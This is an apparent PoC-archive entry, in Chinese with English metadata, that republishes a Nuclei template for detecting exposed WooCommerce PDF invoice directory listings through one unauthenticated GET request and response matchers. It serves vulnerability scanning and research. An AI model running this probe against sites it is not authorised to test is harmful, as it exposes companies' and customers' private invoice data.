---
title: 'wp-woocommerce-pdf-invoice-listing: Woocommerce - PDF Invoice Exposure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: WooCommerce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-woocommerce-pdf-invoice-listing.yaml
biupoc_url: https://poc.biu.life/ti/J2jxGZ1rJVr3gN7y54LBG4ZJEa98nF3F770zdy9W2Bh5Pk0vRdJac_QHoYr-8PTHsYOge04x1wQmfXehk9J8NwgbND9dDFSBa-ikWUypqw0
references:
- https://github.com/WadQamar10/Templates/blob/main/wp-woocommerce-pdf-invoice-listing.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
- https://github.com/projectdiscovery/nuclei-templates
---

# wp-woocommerce-pdf-invoice-listing: Woocommerce - PDF Invoice Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J2jxGZ1rJVr3gN7y54LBG4ZJEa98nF3F770zdy9W2Bh5Pk0vRdJac_QHoYr-8PTHsYOge04x1wQmfXehk9J8NwgbND9dDFSBa-ikWUypqw0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WooCommerce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in Woocommerce allows remote unauthenticated attackers to access company invoices and other sensitive information.

## PoC

```yaml
id: wp-woocommerce-pdf-invoice-listing

info:
  name: Woocommerce - PDF Invoice Exposure
  author: mohammedsaneem,sec_hawk
  severity: medium
  description: A vulnerability in Woocommerce allows remote unauthenticated attackers to access company invoices and other sensitive information.
  reference:
    - https://twitter.com/sec_hawk/status/1426984595094913025?s=21
    - https://github.com/Mohammedsaneem/wordpress-upload-information-disclosure/blob/main/worpress-upload.yaml
    - https://woocommerce.com/products/pdf-invoices/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: wordpress,listing,exposure,woocommerce,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/uploads/pdf-invoices/"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Index of /wp-content/uploads/pdf-invoices"
          - "Parent Directory"
          - ".pdf"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100ce4000e5a9cdf32307ca12f6980618e5d78c7706ec239870a1f327bda0273032022023178dd9e844ddbc1fb510cccc27b114b3d456488f0ed6b4307d108beb7703a0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-woocommerce-pdf-invoice-listing-woocommerce-pdf-invoice-exposure.yaml`](../../pocs/2025/2025_wp-woocommerce-pdf-invoice-listing-woocommerce-pdf-invoice-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-woocommerce-pdf-invoice-listing.yaml
- https://github.com/WadQamar10/Templates/blob/main/wp-woocommerce-pdf-invoice-listing.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://www.ddosi.org/one-fox-v5/
- https://github.com/projectdiscovery/nuclei-templates
